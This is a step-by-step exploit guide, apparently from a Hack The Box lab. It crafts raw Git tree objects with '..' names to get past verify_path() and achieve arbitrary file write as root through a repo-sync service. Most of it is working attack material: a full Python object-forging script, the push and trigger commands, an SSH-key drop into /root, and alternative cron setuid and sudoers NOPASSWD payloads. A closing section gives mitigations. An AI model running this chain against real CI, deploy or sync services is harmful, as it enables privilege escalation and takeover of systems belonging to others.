# Git Object Injection → Path Traversal (bypassing `verify_path()`)

## The Core Idea

Many services **clone a Git repository and then write its files to disk** — CI/CD
runners, auto-deploy hooks, static-site generators, backup tools, and
"template-sync" jobs. These services typically read the file list with
`git ls-tree` (or a checkout) and copy each entry into a destination directory:

```python
target = os.path.join(stage_path, filepath)   # filepath comes from the repo
os.makedirs(os.path.dirname(target), exist_ok=True)
open(target, "wb").write(contents)
```

If `filepath` is attacker-controlled and contains `../` sequences, `os.path.join`
happily resolves outside `stage_path`, giving **arbitrary file write** as the
user running the sync — often `root` or a privileged service account.

The catch: **Git normally refuses to create a repo whose paths contain `..`.**
The `git add` / commit machinery runs `verify_path()`, which rejects tree entry
names like `..`, `.git`, absolute paths, etc. So you cannot build the malicious
repo with ordinary Git commands.

**The technique:** bypass `verify_path()` by writing the Git objects
(blobs, trees, commit) **directly into `.git/objects/`** and pointing a ref at
the crafted commit. The object database stores whatever bytes you give it — it
does not re-run path validation. On `git push`, the server stores the objects
verbatim, and the downstream consumer checks them out with the traversal intact.

> **Transferable principle:** a security check that lives in one layer (the Git
> CLI's `verify_path()`) is worthless if an attacker can address the layer
> beneath it (the raw object store). Anything that consumes raw Git tree output
> must re-validate paths itself.

---

## Prerequisites Checklist

- [ ] A service clones a repo you can write to (push access or ability to create a repo)
- [ ] The service writes repo file contents to disk using an **unsanitized** path join
- [ ] The service runs as a **more privileged** user than you (root / dedicated service user)
- [ ] You know (or can guess) the **depth** of the destination directory, to pick the right number of `../`
- [ ] A write target that yields escalation (`/root/.ssh/authorized_keys`, a cron file, a sudoers drop-in, a systemd unit, etc.)

---

## Background: how Git stores a commit

Git is a content-addressed object store. Four object types matter here:

| Object | What it holds | Addressed by |
|--------|---------------|--------------|
| **blob**   | raw file contents (no name) | SHA-1 of the content + header |
| **tree**   | a directory listing: `(mode, name, sha)` entries pointing to blobs/trees | SHA-1 |
| **commit** | a pointer to one root tree + metadata (author, parent, message) | SHA-1 |
| **ref**    | a human name (`refs/heads/main`) → a commit SHA | file in `.git/refs/` |

Every object is stored as:

```
<type> <length>\0<payload>
```

…then **zlib-compressed** and written to `.git/objects/ab/cdef…` where `ab` is
the first 2 hex chars of the object's SHA-1 and the rest is the filename.

A **tree entry** is encoded as:

```
<ascii-mode> <space> <name> \0 <20-byte-binary-sha>
```

Common modes:

| Mode     | Meaning |
|----------|---------|
| `100644` | regular file (blob) |
| `100755` | executable file |
| `40000`  | subdirectory (tree) — note: **no leading zero** |
| `120000` | symlink |

**The key insight:** the `name` field of a tree entry is just bytes. Nothing in
the object format forbids `name` from being `..`. The *only* thing that rejects
it is `verify_path()`, which runs during `git add`/`write-tree` — **not** when an
object is written to the store or transferred over the wire. So if we build the
tree bytes ourselves with `name = ".."`, Git stores and ships them happily.

---

## How the traversal tree is shaped

Say the sync service writes to:

```
/home/git/template-staging/<owner>/<repo>/
```

That's the base. We want to land a file at:

```
/root/.ssh/authorized_keys
```

To escape `…/<owner>/<repo>/` and reach `/root/`, we build a nested chain of
trees whose entry names are `..`, ending in `root → .ssh → authorized_keys`.
Conceptually the resolved path becomes:

```
../../../../../root/.ssh/authorized_keys
```

As a tree hierarchy (each box is a tree object, arrows are entries):

```
root tree
 ├── 100644 README.md        → blob("# Template\n")   (benign, keeps repo valid)
 └── 40000  ".."             → tree L1
                                 └── 40000 ".."        → tree L2
                                       └── 40000 ".."  → tree L3
                                             └── 40000 ".." → tree L4
                                                   └── 40000 ".." → tree "root"
                                                         └── 40000 ".ssh" → tree ".ssh"
                                                               └── 100644 authorized_keys → blob(our pubkey)
```

> **Counting the `..`:** the number of `..` you need equals how many directory
> levels you must climb from the staging path to your target's parent. Get this
> wrong and the file lands in the wrong place (or the write fails). When unsure,
> read the sync script to see exactly how `stage_path` is built, or test with a
> harmless marker file first.

---

## Step 1 — Generate the payload you want to write

For an SSH-key drop (most reliable root path):

```bash
ssh-keygen -t ed25519 -f /tmp/.k -N ''
# /tmp/.k      → private key (keep)
# /tmp/.k.pub  → public key (goes into authorized_keys)
```

Other useful write targets depending on the service user and OS:

- `/root/.ssh/authorized_keys` — direct root SSH (needs `PubkeyAuthentication yes`)
- `/etc/cron.d/<name>` — root cron job (write a line like `* * * * * root chmod u+s /bin/bash`)
- `/etc/sudoers.d/<name>` — e.g. `youruser ALL=(ALL) NOPASSWD:ALL`
- a `.bashrc` / profile script for the target user
- a systemd unit or an existing script the service later executes

---

## Step 2 — Create the repo the service will clone

Log into the Git host (Gitea/Gitea-like) with any credentials you have, and
**create a repository the sync service will actually pick up**. In the Nexus
case the service only syncs repos marked as **templates**, so the repo must be
flagged accordingly. Then clone it locally:

```bash
cd /tmp
git clone http://user:'password'@git.target.htb/user/rce.git
cd rce
touch README.md       # a benign tracked file keeps the tree well-formed
```

---

## Step 3 — Build the malicious objects with `build.py`

This script constructs the blobs/trees/commit by hand and writes them straight
into `.git/objects/`, then points `refs/heads/main` at the crafted commit.

```python
#!/usr/bin/env python3
import hashlib, zlib, os, subprocess, sys, time

def write_obj(data, t):
    # Git object = "<type> <len>\0<payload>", zlib-compressed, named by its SHA-1.
    h   = ("%s %d" % (t, len(data))).encode() + b"\x00"
    s   = h + data
    sha = hashlib.sha1(s).hexdigest()
    d   = os.path.join(".git", "objects", sha[:2])
    os.makedirs(d, exist_ok=True)
    p = os.path.join(d, sha[2:])
    if not os.path.exists(p):
        open(p, "wb").write(zlib.compress(s))
    return sha

def entry(mode, name, sha):
    # One tree entry: "<mode> <name>\0" + 20 raw SHA bytes.
    # 'name' can be ".." here because we never go through verify_path().
    return ("%s %s" % (mode, name)).encode() + b"\x00" + bytes.fromhex(sha)

if not os.path.isdir(".git"):
    print("Run inside a git repo"); sys.exit(1)

# Read the public key we want to plant.
r = subprocess.run(["cat", "/tmp/.k.pub"], capture_output=True, text=True)
if r.returncode != 0:
    print("ssh-keygen -t ed25519 -f /tmp/.k -N ''"); sys.exit(1)
key = r.stdout.strip() + "\n"

# --- blobs ---
blob   = write_obj(key.encode(), "blob")       # authorized_keys contents
readme = write_obj(b"# Template\n", "blob")     # benign README

# --- innermost trees: .ssh/authorized_keys, then root/.ssh ---
ssh_t = write_obj(entry("100644", "authorized_keys", blob), "tree")  # .ssh/
cur   = write_obj(entry("40000", ".ssh", ssh_t), "tree")             # root/
fir   = write_obj(entry("40000", "root", cur), "tree")               # points to root/

# --- stack 4 '..' trees ---
for i in range(4):
    fir = write_obj(entry("40000", "..", fir), "tree")

# --- root tree: benign README + a 5th '..' entry ---
root = write_obj(
    entry("100644", "README.md", readme) + entry("40000", "..", fir),
    "tree"
)

# --- commit pointing at the root tree ---
ts  = int(time.time())
c   = "tree %s\nauthor x <x@x> %d +0000\ncommitter x <x@x> %d +0000\n\ninit\n" % (root, ts, ts)
sha = write_obj(c.encode(), "commit")

# --- point main at our commit ---
os.makedirs(os.path.join(".git", "refs", "heads"), exist_ok=True)
open(os.path.join(".git", "refs", "heads", "main"), "w").write(sha + "\n")
print("Done: " + sha)
```

Run it:

```bash
python3 /tmp/build.py
# Done: 025b473292e1fdcdb027771defd8d3d0279c709f
```

### Walking the object graph the script builds

1. `blob` ← the public key bytes.
2. `ssh_t` ← a tree with one entry `authorized_keys → blob`. This *is* the `.ssh`
   directory's contents.
3. `cur` ← a tree with one entry `.ssh → ssh_t`. This is `root/`'s contents.
4. `fir` ← a tree with one entry `root → cur`. We now have `root/.ssh/authorized_keys`.
5. The `for i in range(4)` loop wraps `fir` in **four** `..` trees.
6. The root tree adds the **fifth** `..` entry (plus the benign `README.md`).

Net effect: when the consumer walks the tree, the path to the key resolves to
`../../../../../root/.ssh/authorized_keys` — exactly the traversal needed to
climb out of `/home/git/template-staging/<owner>/<repo>/` into `/root/`.

> **Why `README.md` at the root?** It keeps the repository looking like a normal,
> valid template so the sync service processes it without erroring, and it gives
> the loop a sane root tree with real content.

---

## Step 4 — Push the crafted history

```bash
git push -u origin main --force
```

The push transfers the raw objects to the server. The server stores them as-is;
it does **not** re-run `verify_path()` on receive for these objects, so the `..`
entries survive.

> If the host rejects the push, some servers enable `receive.fsckObjects` /
> `transfer.fsckObjects`, which *can* flag malformed trees. If so, you may need a
> server with fsck disabled (common default) or to adjust the payload. Nexus and
> most default Gitea setups accept it.

---

## Step 5 — Trigger / wait for the sync, then verify

The sync usually runs on a timer. Confirm from the service side if you have a log:

```bash
cat /var/log/template-sync.log
```

```
[..] Template sync starting
[..] Found 2 template repo(s)
[..] Syncing template: user/rce
[..]     synced: README.md
[..]     synced: ../../../../../root/.ssh/authorized_keys   ← traversal landed
[..] Template sync complete
```

Discover timers if you don't know the interval:

```bash
systemctl list-timers --all
```

---

## Step 6 — Collect your access

```bash
ssh -i /tmp/.k root@target.htb
id        # uid=0(root)
```

If you targeted cron/sudoers instead, trigger the respective mechanism (wait for
cron, or run `sudo -l` / `sudo su`).

---

## Why This Works — the two conditions

| Condition | Why it matters |
|-----------|----------------|
| Service writes repo paths with **unsanitized** `os.path.join` | lets the `..` escape the staging dir |
| You can **inject raw tree bytes** containing `..` | normal Git won't produce them; raw objects bypass `verify_path()` |

Remove either and it fails:
- Sanitized join (normalize + containment check) → `..` is rejected or clamped.
- No way to inject raw objects → you can't build a repo with `..` paths at all.

---

## Detection & Defensive Mitigations

**Sanitize every path derived from a repo** before joining. Normalize and verify
containment:

```python
base = os.path.realpath(stage_path)
target = os.path.realpath(os.path.join(base, filepath))
if not (target == base or target.startswith(base + os.sep)):
    raise ValueError("path traversal blocked: %r" % filepath)
```

**Reject dangerous components outright** — any path element equal to `..`, any
absolute path, and `.git` entries. Don't rely on string checks alone; always
resolve with `realpath` and compare against the real base.

**Run sync/CI services as an unprivileged, sandboxed user** with no write access
to `/root`, `/etc/cron.d`, `/etc/sudoers.d`, systemd unit dirs, etc. Prefer a
chroot/container/namespace so even a successful traversal lands nowhere useful.

**Enable Git fsck on the server** to reject malformed objects:

```ini
# server-side git config
[receive]
    fsckObjects = true
[transfer]
    fsckObjects = true
```

This flags trees containing `..`/`.git`/absolute names on push.

**Prefer `git archive` or a real checkout** over hand-parsing `git ls-tree`
output. A checkout goes through Git's own path validation; parsing `ls-tree`
yourself and writing files manually re-introduces the vulnerability.

**Monitor** for files appearing outside the staging root, and for pushes that
produce tree entries with suspicious names.

---

## Quick Reference

```bash
# 1. Make the key to plant
ssh-keygen -t ed25519 -f /tmp/.k -N ''

# 2. Create a repo the service clones (template flag if required), then:
cd /tmp
git clone http://user:'PASS'@git.target.htb/user/rce.git
cd rce && touch README.md

# 3. Build raw objects with the traversal (adjust '..' depth to the target)
python3 /tmp/build.py          # writes .git/objects/* and refs/heads/main

# 4. Ship it
git push -u origin main --force

# 5. Wait for the sync timer / watch the log
systemctl list-timers --all
cat /var/log/template-sync.log

# 6. Use the access
ssh -i /tmp/.k root@target.htb
```

**Core takeaways to carry forward:**
1. Any service that *ingests a repo and writes files* is a candidate for this.
2. `git ls-tree`/checkout paths are attacker-controlled — treat them as untrusted input.
3. `verify_path()` is client-side; raw objects in `.git/objects/` bypass it.
4. The grep-level recon pattern across any codebase:
   `os.path.join(<trusted_base>, <name_from_untrusted_source>)` with no
   `realpath` + containment check = arbitrary file write (the Zip Slip family).
